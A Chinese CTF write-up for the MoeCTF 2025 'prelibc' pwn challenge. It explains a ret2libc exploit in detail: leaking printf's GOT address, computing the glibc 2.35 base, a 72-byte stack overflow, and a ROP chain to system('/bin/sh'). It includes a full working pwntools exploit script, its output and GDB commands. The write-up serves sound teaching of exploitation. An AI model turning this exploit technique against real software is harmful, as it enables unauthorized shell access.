---
aliases:
  - "/knowledge/class/1_2025moe/%E5%8A%A8%E6%80%81/05-%E8%AE%A4%E8%AF%86libc/"
---
# [3] 认识libc —— 从「泄露」到「算基址」再到 ret2libc

> 前两题要么用程序自己的后门，要么自己写 shellcode。
> 这题把两者都堵死了：**`.text` 里没有 `system`**，同时又**不让你的 shellcode 跑**（NX）。
>
> 出路只有一个：去 **libc** 里借代码。而借之前，你必须先知道 libc 现在被加载到了哪里——
> 这就是「泄露 → 算基址 → 跳到 libc 里的 system」这套经典连招。

## 1. 附件与保护

```
prelibc.zip  →  pwn          (ELF 64-bit, 动态链接, not stripped)
                 libc.so.6   (Ubuntu GLIBC 2.35-0ubuntu3.10)
```

| 保护 | 状态 |
|---|---|
| Arch | amd64 |
| PIE | **关闭**（EXEC） |
| Canary | **关闭** |
| NX | 开启 |
| RELRO | Partial |

**PIE 关着**——`0x403ff0`、`0x401233` 这些地址就是运行时地址，不用加基址。
**但 libc 有 ASLR**，每次加载位置都不同，所以必须泄露。

## 2. 前置知识：为什么 libc 能用

程序里所有 `printf`、`puts`、`read`、`system` 这类函数，**本体都不在程序自己的文件里**，
而在动态库 `libc.so.6` 中。程序只是留了一个「跳到 libc」的入口（PLT）。

所以：

```c
// 程序里写的
printf("hello");

// 实际编译成
call printf@plt        // PLT 再到 GOT，GOT 里存着 libc 里 printf 的真实地址
```

**关键点**：libc 是一个「整体」被映射进内存的，所有函数之间的**相对位置是固定的**。
也就是说：

```
libc 基址 + printf 的偏移  = printf 的真实地址
libc 基址 + system 的偏移  = system 的真实地址
```

只要拿到**任意一个**函数的真实地址，就能算出基址，进而算出**所有**函数的地址。

```
libc_base = leak - offset_of(leak_function)
system    = libc_base + offset_of(system)
```

偏移从哪来？直接从题干附的 `libc.so.6` 里读——**所以随题附带的 libc 千万别扔**。

## 3. 逆向分析

### 3.1 三个函数

```bash
nm ./pwn | grep -E ' [Tt] '
```
```
0000000000401186 T setup
00000000004011eb T vuln
0000000000401233 T main
```

### 3.2 main：把 printf 的地址当礼物送给你

```asm
0000000000401233 <main>:
  1240:  call   setup                        ; 只有 setvbuf，没调 printf
  1245:  lea    rax,"The Oracle speaks..."
  124f:  call   puts@plt
  1254:  lea    rax,"There is no system function in the .text segment."
  125e:  call   puts@plt
  1263:  mov    rax,QWORD PTR [rip+0x2d86]   # ★ 403ff0 <printf@GLIBC_2.2.5>
  126a:  mov    rsi,rax                      ;   从 GOT 里取出 printf 的当前值
  126d:  lea    rax,"A gift of forbidden knowledge, the location of 'printf': %p\n"
  1277:  call   printf@plt                    ; ★ printf(... %p, *(void**)printf@got)
  1286:  call   vuln
  1290:  pop    rbp
  1291:  ret
```

`0x403ff0` 是 `printf` 的 **GOT 表项**。GOT 里存的就是「printf 在 libc 里的真实地址」，
被原封不动地 `%p` 打印出来了。

> **这是题目故意给的「gift」**：正常的题不会白送你基址，但作为「认识 libc」的第一题，
> 作者直接把最麻烦的一步（找泄露点）省掉了，让你专注在「算基址 + 跳过去」。

实测泄露出来的确实是 libc 地址：

```
A gift of forbidden knowledge, the location of 'printf': 0x7fdb316606f0
```

核对一下：`0x7fdb316606f0` 的低 12 位是 `0x6f0`，减去 `0x...606f0` 得到
`0x7fdb31600000`——**正好页对齐**。页对齐是「基址算对了」的强证据，exp 里我就用这个做断言。

### 3.3 vuln：溢出的地方

```asm
00000000004011eb <vuln>:
  11f3:  sub    rsp,0x40                     ; 栈帧 0x40
  11f7:  lea    rax,"Now, show me what you can do with this knowledge:"
  1201:  call   puts@plt
  1206:  lea    rax,"> "
  1215:  call   printf@plt
  121a:  lea    rax,[rbp-0x40]                ; ★ 缓冲区在 rbp-0x40
  121e:  mov    edx,0x100                     ; ★ 但允许读 0x100 字节
  1223:  mov    rsi,rax
  1226:  mov    edi,0x0
  122b:  call   read@plt                      ; read(0, rbp-0x40, 0x100)
  1231:  leave
  1232:  ret
```

`0x40` 的缓冲区读 `0x100` 字节 —— 溢出得很充分。

### 3.4 算偏移

```
缓冲区 rbp-0x40   ←  从这开始写
saved rbp rbp+0   ←  中间隔 0x40 = 64 字节
返回地址  rbp+8   ←  再隔 8 字节
```

**偏移 = 0x40 + 8 = 64 + 8 = 72 字节。**

对比一下前一道 EZtext 的 16 字节，这题是 `sub rsp,0x40` 所以是 72——
**偏移永远看 `lea rax,[rbp-0x??]` 里的 `??`，不要背数字**。

## 4. 需要的 libc 偏移

从题干附带的 `libc.so.6` 里取：

```python
from pwn import *
libc = ELF('./libc.so.6', checksec=False)
print(hex(libc.symbols['printf']))    # 0x606f0
print(hex(libc.symbols['system']))    # 0x50d70
print(hex(next(libc.search(b'/bin/sh\x00'))))   # 0x1d8678
```

还要两个 ROP gadget（在 libc 里，用 `ROPgadget` 或已知偏移找）：

```bash
ROPgadget --binary libc.so.6 | grep -E ': pop rdi ; ret$'
ROPgadget --binary libc.so.6 | grep -E ': ret$'
```

glibc 2.35 上常用的是：

| gadget | 偏移 | 作用 |
|---|---|---|
| `pop rdi ; ret` | `0x2a3e5` | 给 `system` 传第一个参数 |
| `ret` | `0x29139` | 栈 16 字节对齐（和 EZtext 同一个理由） |

### 4.1 为什么要 `pop rdi`

`system(const char *command)` 的参数通过 `rdi` 传递。
我们不能「调用」函数，只能「返回」到它，所以得先找到一条 `pop rdi; ret`，
把 `rdi` 填成 `"/bin/sh"` 的地址，然后 `ret` 到 `system`。

```
payload 的栈布局：
  [ 72 字节填充 ]
  [ ret gadget        ]  ← 对齐，白吃一个返回地址
  [ pop rdi ; ret     ]  ← 执行后 rdi = 下一个值
  [ &"/bin/sh"        ]  ← 被 pop 进 rdi
  [ system            ]  ← ret 到这里，system(rdi)
```

`"/bin/sh"` 的地址从 libc 里搜（`next(libc.search(b'/bin/sh\x00'))`）。

## 5. 利用

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""[3] 认识libc / prelibc —— 第一个 ret2libc"""
from pwn import *
context(arch='amd64', os='linux', log_level='info')
D = '/home/kali/moe/3 认识libc/prelibc'

def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(D + '/pwn_local', cwd=D)   # pwn_local: 已 patchelf 到题目原版 ld-2.35

libc = ELF(D + '/libc.so.6', checksec=False)
io = start()

# ① 收礼物：printf 的真实地址
io.recvuntil(b"the location of 'printf': ")
leak = int(io.recvline().strip(), 16)

# ② 算 libc 基址
libc.address = leak - libc.symbols['printf']
log.success(f"printf leak = {hex(leak)}")
log.success(f"libc base   = {hex(libc.address)}")
assert libc.address & 0xfff == 0, "libc 基址没有页对齐，泄露值解析错了"   # ★ 自检

# ③ 从 libc 里取出需要的东西
pop_rdi = libc.address + 0x2a3e5
ret     = libc.address + 0x29139
system  = libc.symbols['system']
binsh   = next(libc.search(b'/bin/sh\x00'))
log.info(f"system={hex(system)}  binsh={hex(binsh)}")

# ④ 溢出 + ROP
payload = flat(b'A'*72, ret, pop_rdi, binsh, system)
io.sendlineafter(b'> ', payload)

io.sendline(b'echo PWNED; cat flag 2>/dev/null')
print(io.recvall(timeout=3).decode(errors='replace'))
```

几个设计上的细节，值得注意：

### 5.1 `assert libc.address & 0xfff == 0` 是在救命

如果泄露值解析错了（比如把 PLT 地址当成 libc 地址，或者读串了），
算出来的「基址」一般**不会页对齐**。libc 一定是按页（0x1000）加载的，
所以这个断言能立刻抓出错误，而不是让你在后面被一个莫名其妙的
`Segmentation fault` 搞半天。

**这是写 exploit 时非常值得保留的习惯**：每算一个基址，都验一下页对齐。

### 5.2 为什么用 `pwn_local`

题干带的 `libc.so.6` 是 **2.35**，而本机 Kali 是 **2.42**。
如果用系统库跑，泄露出来的是 2.42 的 printf，
但我们用 2.35 的偏移去减 —— **基址就是错的**，后面必然崩。

所以先 `patchelf` 把程序改成用题目的 loader：

```bash
patchelf --set-interpreter /home/kali/libc235/ld-2.35.so \
         --set-rpath "/home/kali/moe/3 认识libc/prelibc" \
         pwn_local
```

> `--set-rpath` 必须是**绝对路径**。写相对路径时 ld 找不到 `libc.so.6`，
> 会静默退回系统库，报 `version GLIBC_2.35 not found`。

不打这个补丁也能跑的一种做法是：本地调试时改用**系统 libc 的偏移**
（`ELF('/lib/x86_64-linux-gnu/libc.so.6')`），漏洞逻辑完全一样，只是常数不同。
两种都行，但用题目原版库更贴近线上。

### 5.3 `sendlineafter(b'> ', payload)` 不能加换行

`'> '` 之后是 `read(0, buf, 0x100)`，它按字节读。
如果用 `sendlineafter`，`\n` 会追加在 `system` 地址后面，
虽然一般不影响（ROP 已经执行完），但更规范的是 `sendafter`。

这里用 `sendlineafter` 之所以没问题，是因为多出来的 `0x0a` 落在 `system` 之后的栈上，
而那时我们已经在 shell 里了。**但换别的题就可能坏事，建议养成用 `sendafter` 的习惯。**

### 实测结果

```
[+] printf leak = 0x7fdb316606f0
[+] libc base   = 0x7fdb31600000
[*] system=0x7fdb31650d70  binsh=0x7fdb317d8678
PWNED
moectf{local_test_flag_2025}
```

## 6. GDB 调试命令

这题的调试重点：**确认泄露的是 libc 地址**、**确认偏移 72**、**确认 ROP 链执行顺序**。

### 6.1 先确认 GOT 里到底存的是什么

```bash
gdb -q ./pwn_local
```

```gdb
b *main+0x3a        # 0x126d 附近，读 GOT 之后、printf 之前
r
```

```gdb
p/x $rax                       # 从 GOT 取出的值
x/gx 0x403ff0                  # 直接看 printf 的 GOT 表项
```

两种情况要会分辨：

- 值形如 `0x7f....` → **已经是 libc 真实地址**，可以直接减偏移（本题就是这样）。
- 值形如 `0x4010xx` → 还是 PLT stub（延迟绑定尚未触发），此时泄露的是 PLT 地址，
  **不能减 printf 的 libc 偏移**。遇到这种要么先触发一次 printf，要么改泄漏别的已解析函数。

> 判断方法一句话：**`0x7f` 开头是 libc，`0x40` 开头是 PLT。**
> 再加一道保险：`libc_base & 0xfff == 0`（页对齐）。

### 6.2 用 vmmap 对照，一锤定音

程序跑起来、泄露打印完之后：

```gdb
vmmap
```

找到 libc 那一行：

```
0x7fdb31600000  0x7fdb317d8000  0x1d8000  r--p  /home/kali/moe/.../libc.so.6
```

**把这个起始地址，和 exp 里算出来的 `libc base` 对比**——一致就说明整套推导没错。
这是最直接的验证方式，比任何间接推断都可靠。

### 6.3 确认偏移 72

```gdb
b *vuln+0x40        # 0x122b，read 调用处
c
info registers rsi rdx
p/x $rbp
```

```gdb
p/x $rsi                # 缓冲区地址，应等于 $rbp-0x40
p/x ($rbp+8) - $rsi     # ★ 应该是 0x48 = 72
```

这就是「现场量偏移」的标准动作。

### 6.4 看 ROP 链被写进去的样子

执行完 read 之后：

```gdb
x/8gx $rsi
```

应看到：

```
0x...:  0x4141414141414141   ← 'A'*8
...     （共 9 组 0x41...）
0x...:  0x00007fdb31629139   ← ret gadget   (base + 0x29139)
0x...:  0x00007fdb3162a3e5   ← pop rdi; ret (base + 0x2a3e5)
0x...:  0x00007fdb317d8678   ← "/bin/sh"
0x...:  0x00007fdb31650d70   ← system
```

**这四个 8 字节按顺序出现，就说明 payload 拼对了。**

### 6.5 一步步跟 ROP

```gdb
b *vuln+0x4e          # 0x1232，ret 指令
c
x/4gx $rsp            # 看栈顶四个值
```
```gdb
si                    # ret → 进入 ret gadget（对齐）
si                    # ret → 进入 pop rdi; ret
info registers rdi    # 此时 rdi 应该是 "/bin/sh" 的地址
si                    # ret → 跳进 system
```

在 `system` 入口：

```gdb
x/s $rdi              # 确认是 "/bin/sh"
p/x $rsp & 0xf        # 应该是 0x8（对齐正确）
```

如果这里是 `0x0`，`system` 里会崩在 `movaps`——说明漏了那个 `ret` gadget。

### 6.6 pwntools 挂 gdb

```python
io = start()
io.recvuntil(b"the location of 'printf': ")
leak = int(io.recvline().strip(), 16)
libc.address = leak - libc.symbols['printf']

gdb.attach(io, gdbscript=f'''
vmmap
b *vuln+0x40
c
''')
pause()
payload = flat(b'A'*72, libc.address+0x29139, libc.address+0x2a3e5,
               next(libc.search(b'/bin/sh\x00')), libc.symbols['system'])
io.sendafter(b'> ', payload)
```

`vmmap` 放在 gdbscript 最前面，attach 上去立刻就能看到 libc 基址，方便和 python 里算的对照。

### 6.7 命令速查

| 命令 | 作用 |
|---|---|
| `x/gx 0x403ff0` | ★ 看 printf 的 GOT 表项（`0x7f…`=libc，`0x40…`=PLT） |
| `vmmap` | ★ 看 libc 真实加载基址，和算出来的对比 |
| `p/x ($rbp+8) - $rsi` | 现场量偏移，确认 72 |
| `x/8gx $rsi` | 看 ROP 链布局 |
| `b system` + `x/s $rdi` | 确认参数是 `/bin/sh` |
| `p/x $rsp & 0xf` | 检查 16 字节栈对齐 |
| `got` / `plt`（pwndbg） | 列所有 GOT/PLT 项 |
| `rop --grep "pop rdi"`（pwndbg） | 在程序里搜 gadget |
| `ROPgadget --binary libc.so.6` | 在 libc 里搜 gadget |

> **一个调试套路**：算完基址先在 gdb 里 `vmmap` 对一下。
> 只要这一步对上，后面基本不会错；对不上就一定是「泄露值 / 偏移 / 库版本」三者之一出了问题，
> 从这三处挨个排查，比盲改 payload 快得多。
